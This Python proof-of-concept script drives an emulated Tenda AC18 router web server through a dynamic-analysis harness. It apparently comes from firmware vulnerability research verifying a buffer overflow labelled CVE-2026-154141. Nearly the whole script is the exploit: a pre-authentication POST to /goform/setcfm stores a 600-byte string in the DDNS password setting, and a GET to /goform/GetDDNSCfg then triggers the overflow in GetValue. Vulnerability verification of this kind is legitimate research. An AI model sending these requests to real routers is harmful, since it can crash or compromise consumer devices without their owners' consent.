import json
import sys
import time
from pathlib import Path

sys.path.insert(0, '/home/vboxuser/truth35-dynamic-20261219')
from mango.dynamic import dynamic_runner

rootfs = '/home/vboxuser/ac15-rootfs'
binary = '/home/vboxuser/ac15-rootfs/bin/httpd-ac18'
out = Path('/home/vboxuser/cross-fw/tenda-ac18/dyn-rulefix/cve_2026_154141_poc.json')

runtime = dynamic_runner.find_runtime('arm', rootfs, binary)
print('runtime', runtime.get('label') if runtime else None, flush=True)
if not runtime:
    raise SystemExit('no runtime')

session = dynamic_runner.ServiceSession(
    runtime, port=80, host='192.168.0.1', bootstrap_path='/main.html', ready_timeout=10)
ok = session.start()
print('started', ok, session.error, 'cookie', bool(session.cookie), flush=True)
if not ok:
    raise SystemExit(1)

def req(method, path, body, desc):
    return session.request({
        'function': 'cve-2026-154141', 'sink': 'GetValue', 'sink_category': 'bof',
        'param': 'name0/value0', 'value': body, 'path': path, 'method': method,
        'host': '192.168.0.1', 'port': 80,
        'headers': {'Host': '192.168.0.1:80',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Content-Length': str(len(body.encode())),
                    'Connection': 'close'},
        'body': body, 'channel': 'form', 'desc': desc,
    }, timeout=4.0)

result = {'runtime': runtime.get('label'), 'requests': []}
try:
    # 1. write the CVE config key via the pre-auth generic setcfm handler
    body = 'save=1&name0=adv.ddns1.pwd&value0=' + 'A' * 600
    r1 = req('POST', '/goform/setcfm', body, 'CVE-2026-154141 set adv.ddns1.pwd=600 A')
    result['requests'].append({'phase': 'setcfm', 'status': r1.get('status'),
                               'detail': r1.get('detail'), 'signal': r1.get('signal')})
    print('setcfm', r1.get('status'), r1.get('detail'), r1.get('signal'), flush=True)
    if not r1.get('status') == 'no-crash':
        result['aborted'] = 'setcfm did not leave the service alive'
    else:
        # 2. read back via the CVE function's endpoint
        r2 = req('GET', '/goform/GetDDNSCfg', '', 'CVE-2026-154141 trigger GetValue(adv.ddns1.pwd)')
        result['requests'].append({'phase': 'GetDDNSCfg', 'status': r2.get('status'),
                                   'detail': r2.get('detail'), 'signal': r2.get('signal')})
        print('GetDDNSCfg', r2.get('status'), r2.get('detail'), r2.get('signal'), flush=True)
finally:
    session.stop()
out.write_text(json.dumps(result, ensure_ascii=False, indent=2), encoding='utf-8')
print('wrote', out)
